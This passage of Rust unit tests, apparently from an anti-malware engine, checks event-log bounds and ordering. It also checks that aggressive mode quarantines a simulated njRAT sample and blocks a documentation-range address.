        let kinds: Vec<EventKind> = rt.recent_events(10).iter().map(|e| e.kind).collect();
        assert!(kinds.contains(&EventKind::System));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn event_log_is_bounded_and_ordered() {
        let dir = temp("events");
        let rt = build(&dir, ProtectionMode::Monitor);
        for i in 0..(MAX_EVENTS + 50) {
            rt.push_event(
                EventKind::System,
                Severity::Info,
                format!("e{}", i),
                String::new(),
                None,
                None,
                "test",
                String::new(),
                Vec::new(),
            );
        }
        let all = rt.events_since(0);
        assert_eq!(all.len(), MAX_EVENTS);
        assert!(all.windows(2).all(|w| w[0].seq < w[1].seq));
        let tail = rt.events_since(all[10].seq);
        assert_eq!(tail.len(), all.len() - 11);
        assert_eq!(rt.recent_events(3)[0].seq, all.last().unwrap().seq);
        rt.clear_events();
        assert!(rt.events_since(0).is_empty());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn aggressive_mode_blocks_indicators() {
        let dir = temp("aggressive");
        let mut cfg = Config::default();
        cfg.protection_mode = ProtectionMode::Aggressive;
        cfg.block_network_on_detect = true;
        cfg.kill_on_detect = false;
        let rt = Realtime::new(Engine::builtin(), cfg, &dir.join("vault"));
        let samples_dir = dir.join("samples");
        let samples = selftest::generate_samples(&samples_dir).unwrap();
        let nj = samples.iter().find(|s| cfs::file_name(&s.path) == "njRAT_sim.exe").unwrap();
        let ev = rt.handle_file(&nj.path).expect("detection");
        assert!(ev.action.contains("quarantined"), "{}", ev.action);
        assert!(ev.action.contains("blocked"), "{}", ev.action);
        assert!(rt.blocked_addresses().contains(&"192.0.2.10".to_string()));
        assert_eq!(rt.stats().blocked, 1);
        assert!(!nj.path.exists());
        let _ = std::fs::remove_dir_all(&dir);
    }
}
